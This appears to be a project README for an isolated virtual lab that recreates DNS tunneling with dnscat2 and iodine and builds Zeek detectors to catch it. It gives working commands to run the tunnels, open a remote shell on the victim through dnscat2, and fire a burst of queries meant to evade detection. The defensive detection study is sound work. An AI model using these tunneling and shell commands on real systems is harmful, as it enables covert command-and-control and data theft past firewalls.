## 1. What this project is

A fully isolated 5-VM virtual lab that recreates a real DNS tunneling / C2-over-DNS attack end-to-end, and builds a custom detection system to catch it.

**What's different here, on purpose:**
- Uses real, public, well-documented tunneling tools (**dnscat2**, then **iodine**) instead of custom-written C2/exfiltration malware
- Uses **OPNsense** as the perimeter firewall
- Runs **Zeek on a separate Sensor VM** in promiscuous mode, not on the victim — mirrors a real SOC monitoring setup (a tap/SPAN port)
- Tests against **two independent tunneling tools** to prove the detector generalizes, not just pattern-matches one tool
- Adds **quantitative validation**: a false-positive check, a before/after network-control comparison, and hard metrics
- Adds a **multi-signal detector** (v2) and a self-red-team **evasion test** against the weaker v1 detector, to show a measured before/after improvement

## 2. Architecture

| Machine | OS | Role |
|---|---|---|
| OPNsense | OPNsense firewall | Dual-homed router/firewall between "inside" and "outside" — only allows DNS (port 53) to cross from LAN to WAN |
| Resolver | Ubuntu + BIND9 | The internal DNS server the Victim uses; forwards special tunnel domains to the Attacker |
| Sensor | Ubuntu + Zeek (built from source) | Passive network monitor in promiscuous mode; runs the custom entropy-based detection script |
| Victim | Ubuntu | The "compromised" machine; runs the tunnel clients (dnscat2, iodine) |
| Attacker | Kali | Outside the firewall; runs the tunnel servers (dnscat2 server, iodined) |

### IP scheme

- OPNsense LAN: `10.0.0.1/24`
- OPNsense WAN: `172.16.0.1/24`
- Resolver: `10.0.0.10`
- Sensor: `10.0.0.20`
- Victim: `10.0.0.30`
- Attacker: `172.16.0.10/24`

### VirtualBox networking

Two **Internal Network** segments (fully isolated, no NAT/internet):
- `intnet-lan` — OPNsense LAN NIC, Resolver, Sensor, Victim
- `intnet-wan` — OPNsense WAN NIC, Attacker

Internal Networks give no route to the real internet, so installs/updates on isolated VMs need a temporary NAT-swap (switch the adapter to NAT, `apt install`, switch back to Internal Network — remember to also revert any static-IP connection profile back to manual/static afterward, not just the adapter type, or the host keeps two IPs and loses the one other VMs expect).

## 3. Creating the 5 VMs

For each VM: VirtualBox → New → assign the right ISO/image, RAM/disk per guest OS defaults (2GB+ RAM is fine for all of these in a lab).

- **OPNsense**: 2 network adapters — Adapter 1 → Internal Network `intnet-lan`, Adapter 2 → Internal Network `intnet-wan`
- **Resolver, Sensor, Victim**: 1 adapter → Internal Network `intnet-lan`
- **Attacker**: 1 adapter → Internal Network `intnet-wan`

**Sensor's adapter must be set to Promiscuous Mode → "Allow All"** (Settings → Network → Advanced) — this lets it see LAN traffic not addressed to it, simulating a SPAN port/tap.

**Take VirtualBox snapshots of all 5 VMs once the full chain is confirmed working — do this every time you reach a known-good state, not just once.**

## 4. OPNsense setup — the critical gotchas

OPNsense ships as a raw `.img`. VirtualBox won't attach `.img` directly, so convert it first:

```
VBoxManage convertfromraw OPNsense-26.7-vga-amd64.img opnsense-disk.vdi --format VDI
```

**Gotcha 1 — live-boot vs installed:** booting straight off this converted disk is a *live/installer* image — it never persists config across reboots. The fix:
1. Create a second, empty VDI disk (e.g. 20GB) and attach it alongside the live-boot disk
2. Boot, log in as `installer` (not `root`), and run the real installer onto that empty disk
3. Once installed, **remove the original small live-boot disk entirely** from Storage settings, leaving only the installed disk

Only after that does OPNsense keep its config across power cycles. Always use OPNsense's own menu option to power off — never force-close the VM window.

Configure interfaces: LAN → `10.0.0.1/24`, WAN → `172.16.0.1/24`.

**Gotcha 2 — the firewall rule must pass UDP, not just TCP.** Add a rule on LAN allowing DNS (port 53) outbound to WAN, protocol **any** (not just TCP). If UDP ever silently drops while `ping`/TCP keep working, don't assume the saved rule is wrong — check the saved config (`/conf/config.xml`) first; the actual cause found here was the **live** pf ruleset drifting out of sync with the saved config after manual `pfctl -f -` overrides, fixed permanently with:
```
configctl filter reload
```
This reloads cleanly from the saved config and is persistent by construction, since a normal reboot already reloads from the same source.

**Diagnostic tip:** if `ping` and `dig ... +tcp` work but plain `dig` (UDP) doesn't, that's the signature of this exact bug — not a routing or BIND problem.

## 5. Resolver setup (BIND9)

Static IP via netplan: `10.0.0.10/24`, gateway `10.0.0.1`.

```
sudo apt install bind9
```

`/etc/bind/named.conf.options`:
```
options {
    directory "/var/cache/bind";
    recursion yes;
    allow-recursion { 10.0.0.0/24; };
    listen-on { 10.0.0.10; };
    allow-query { 10.0.0.0/24; };
    forwarders { 8.8.8.8; };
    dnssec-validation no;
};
```

`/etc/bind/named.conf.local` — one forward zone per tunnel tool, pointing to the Attacker's WAN IP:
```
zone "tunnel.lab" {
    type forward;
    forward only;
    forwarders { 172.16.0.10; };
};

zone "iotun.lab" {
    type forward;
    forward only;
    forwarders { 172.16.0.10; };
};
```

Validate and apply:
```
sudo named-checkconf
sudo systemctl restart bind9
```

**Gotcha:** don't add zones to the main `/etc/bind/named.conf` directly — they belong in `named.conf.local` only (which `named.conf` already includes). A duplicate zone definition across both files causes `named-checkconf` to fail with "zone already exists."

## 6. Sensor setup (Zeek, built from source)

Static IP: `10.0.0.20/24`. Promiscuous mode must be set on this VM's adapter in VirtualBox (see above).

Ubuntu's repos don't carry Zeek reliably — build from source:
```
sudo apt install -y cmake make gcc g++ flex bison libpcap-dev libssl-dev \
  python3 python3-dev swig zlib1g-dev libmaxminddb-dev
wget https://download.zeek.org/zeek-7.0.0.tar.gz
tar xzf zeek-7.0.0.tar.gz
cd zeek-7.0.0
./configure
make -j$(nproc)
sudo make install
```

**Disk-space gotcha:** resizing the VirtualBox virtual disk alone isn't enough — Ubuntu's LVM logical volume stays at its original size. Fix:
```
sudo lvextend -l +100%FREE /dev/ubuntu-vg/ubuntu-lv
sudo resize2fs /dev/ubuntu-vg/ubuntu-lv
```

Zeek installs to `/usr/local/zeek/bin/zeek`. `sudo` doesn't inherit your PATH, so call it with the full path, and live capture always needs `sudo` (or `pcap_error: Operation not permitted`).

### Detection script v1 (entropy only) — `dns_entropy.zeek`

See `detection/dns_entropy.zeek` in this repo.

Run it live:
```
sudo /usr/local/zeek/bin/zeek -i enp0s3 local dns_entropy.zeek
```

### Detection script v2 (multi-signal) — `dns_entropy_v2.zeek` — DONE

Combines three independent signals — entropy, query rate per source, and unique-subdomain count per source — requiring **2 of 3** to fire. See `detection/dns_entropy_v2.zeek` in this repo.

**Two real bugs found and fixed while building this (kept as detection-engineering findings, not just setup notes):**

1. **Counter reset bug.** First attempt used `&write_expire=X` on the two tables, assuming it gave a rolling "count in the last X seconds" window. It doesn't — `&write_expire` only deletes an entry after a period of *inactivity*; every new query refreshes the timer without resetting the count. With near-continuous background traffic, counters never reset and climbed indefinitely. **Fix:** replaced with an explicit `schedule <window> { reset_counters() }` + `clear_table()` pattern for a true fixed-window reset.

2. **False positive on ordinary NTP traffic.** Even after the reset fix, legitimate background NTP lookups (`ntp.ubuntu.com`) were still triggering `signals=2/3` because NTP clients burst several lookups to different pool servers in quick succession. **Fix:** raised `rate_threshold` from 8→15 and `unique_threshold` from 5→8.

Run exactly like v1, just pointing at the new file:
```
sudo /usr/local/zeek/bin/zeek -i enp0s3 local dns_entropy_v2.zeek
```

### Logging variant — `dns_logger.zeek`

A third script, identical to v2's signal logic, but logs **every** DNS request it sees (not just ones that cross the alert threshold) as a CSV row — `timestamp,src,query,entropy,rate,unique,signals` — to `traffic_log.csv`. Built so one single data-collection run could feed both the time-series graph and the metrics table from the same underlying data.

## 7. dnscat2 installation

Two parts: a Ruby **server** (controller, runs on Attacker) and a C **client** (small compiled binary, runs on Victim).

**On Attacker (Kali):**
```
sudo apt update
sudo apt install -y ruby ruby-dev gcc make git
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/server
sudo gem install bundler
sudo bundle install
```
Start it **with `sudo`** — port 53 is privileged (<1024):
```
sudo ruby dnscat2.rb --dns host=0.0.0.0,port=53,domain=tunnel.lab --secret=<your-own-chosen-secret>
```

**On Victim (Ubuntu):**
```
sudo apt update
sudo apt install -y build-essential git
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/client
make
```
Connect (secret must exactly match what the server was started with):
```
./dnscat --dns server=10.0.0.10,port=53,domain=tunnel.lab --secret=<your-chosen-secret>
```

## 8. Victim & Attacker — iodine

Static IP via netplan on Victim: `10.0.0.30/24`, gateway `10.0.0.1` (OPNsense's LAN IP — double-check this; a typo here breaking the default route was a recurring bug, fixed permanently by editing `/etc/netplan/50-cloud-init.yaml` directly rather than patching the live route).

Static IP on Attacker's `intnet-wan` adapter: `172.16.0.10/24`.

Install iodine on both:
```
sudo apt install -y iodine
```

## 9. Running the dnscat2 attack

Once `Session established!` appears at the top-level `dnscat2>` prompt:
```
session -i 1
```
From there, run `shell` (not `exec shell` — plain `shell` creates a persistent interactive session). It prints `New window created: N` — switch into it:
```
window -i N
```
Now you're in a real shell — `whoami`, `pwd`, `ls` etc. work directly. `Ctrl+Z` detaches back to the console without killing it; `quit` from the top-level prompt cleanly exits the whole client.

## 10. Detecting dnscat2

With Zeek running on Sensor, live tunnel traffic produces lines like:
```
MULTI-SIGNAL ALERT src=10.0.0.30 query=...tunnel.lab entropy=3.78 rate=10 unique=7 signals=2/3
```

## 11. False-positive validation

With Zeek running fresh, generate ordinary DNS traffic on Victim:
```
dig google.com
dig wikipedia.org
dig github.com
```
Result: the detector stayed completely silent — zero alert lines.

## 12. Second tool: iodine (proves generalization)

On Attacker:
```
sudo iodined -f -c -P test1234 10.1.1.1/24 iotun.lab
```

On Victim:
```
sudo iodine -P test1234 10.0.0.10 iotun.lab
```

Once connected, confirm the interface came up and test the tunnel:
```
ip addr show dns0
ping -c 10 10.1.1.1
```

**Result:** the same, unmodified `dns_entropy.zeek` script fired on `*.iotun.lab` traffic too (entropy ~5.0–5.2, even higher than dnscat2's ~3.5–3.8 due to iodine's Base128 encoding) — proof the detector generalizes across tools.

## 13. Before/after control: BIND9 Response Rate Limiting — RESULT

Added to Resolver's `named.conf.options`:
```
rate-limit {
    responses-per-second 5;
    window 5;
};
```

**Original hypothesis:** RRL throttles only *repeated identical* responses, and since every dnscat2/iodine query encodes a different random subdomain, RRL would have nothing to catch.

**Actual measured result — the opposite:** with RRL off, both tools connect and operate flawlessly. With RRL on (5 responses/sec), an already-established dnscat2 session died within seconds, and a brand-new connection attempt afterward failed to establish at all. iodine showed the same pattern.

**Conclusion:** BIND9's RRL evidently buckets/throttles by something coarser than the full exact query name (likely zone/owner-name level for forwarded responses), so it meaningfully disrupts both tunneling tools here — a stronger, more defensible result than the original hypothesis.

## 14. Metrics — results from the combined test run

~106 minutes elapsed, 7,582 total DNS queries logged:

| Traffic class | Queries | Flagged (signals ≥2/3) | Flag rate | Time to first alert |
|---|---|---|---|---|
| Background (real OS/NTP noise) | 7,271 | 19 | 0.26% | — (all false positives, explained below) |
| dnscat2 attack | 45 | 5 | 11.1% | 17.4s after first tunnel query |
| iodine (connect attempts + confirmed tunnel) | 224 | 52 | 23.2% | 40.7s after first tunnel query |
| Evasion burst (parallel low-entropy `dig`) | 42 | 14 | 33.3% | <1s (caught in the very first batch) |
| **Total** | **7,582** | **90 (1.19%)** | | |

**False positives, fully explained:** all 19 flagged background queries trace to the "host reputation" side-effect of per-source cumulative counting — every one is from `10.0.0.30` (the same Victim host that ran every attack), in the same 5-second window immediately following an attack burst, on ordinary `ntp.ubuntu.com` / `api.snapcraft.io` lookups. Zero false positives came from the separate, genuinely idle background host, and zero occurred during ~90 minutes of pure idle time with no attack traffic running.

**Entropy by class:**
- dnscat2: mean entropy 3.55 (above the 3.5 threshold) — classic hex/base32 encoding.
- iodine: mean entropy 1.75, but individual values range up to 5.66 — base128-encoded segments are high entropy, but many labels are short enough to fall under the length check.
- Evasion burst: mean entropy 0.00 by design — entropy alone catches nothing; only rate+uniqueness catch it.
- Background: mean entropy 0.00.

## 15. Evasion test (red-teaming the v1 detector)

**Goal:** deliberately beat the v1 (entropy-only) detector with a low-entropy traffic pattern, then show the v2 multi-signal detector still catches it.

**Method:** used the standard `dig` command to generate a burst of short, human-readable, low-entropy subdomain queries against `tunnel.lab` (`report1.tunnel.lab` ... `report20.tunnel.lab`) — no custom tooling, just a standard diagnostic command used to produce the traffic shape a stealthy low-entropy channel would.

**Gotcha:** a sequential loop spreads 20 queries over ~24 seconds (each `dig` takes ~1.2s to SERVFAIL), crossing multiple 5-second detection windows and never accumulating enough in any single window. **Fix:** fire all queries in parallel:
```
for i in $(seq 1 20); do dig @10.0.0.10 report$i.tunnel.lab & done
wait
```

**Result:**
- v1 (entropy-only): completely silent (entropy ≈ 0, well under threshold) — evasion succeeds.
- v2 (multi-signal): fired reliably via rate+uniqueness alone, e.g. `entropy=0.00 rate=16 unique=15 signals=2/3`.

## 16. MITRE ATT&CK mapping

| Technique | ID | Why it applies here |
|---|---|---|
| Application Layer Protocol: DNS | T1071.004 | dnscat2/iodine use DNS queries/responses as the C2 transport |
| Protocol Tunneling | T1572 | MITRE's own description of this ID explicitly names dnscat2 and iodine as example tools |
| Data Encoding: Standard Encoding | T1132.001 | Data is encoded as hex/base32/base128 into DNS labels before transmission |
| Exfiltration Over C2 Channel | T1041 | Any data pulled back travels over the *same* tunnel used for C2, not a separate channel |
| Command and Scripting Interpreter: Unix Shell | T1059.004 | The `shell` command inside dnscat2 spawns `/bin/sh`, demonstrated with `whoami`/`pwd`/`ls` |

## 17. Time-series graph

Built from the `traffic_log.csv` combined data-collection run: a two-panel chart — DNS query volume/minute on top, alert count/minute on bottom — across the full ~106-minute test, with each phase shaded (dnscat2 attack, iodine traffic, evasion burst) and a dashed red line marking the first-alert time in each phase. Delivered as `dns_tunnel_timeline.png` (in this repo's `analysis/` folder).

## 18. Final report

Written up separately, combining all of the above as a comparative study: two tunneling tools, Zeek on its own sensor rather than the victim, a two-tool generalization test, a before/after network control, a multi-signal upgrade with an evasion test, MITRE mapping, metrics, and a time-series graph. See `report/final-report.md` in this repo.
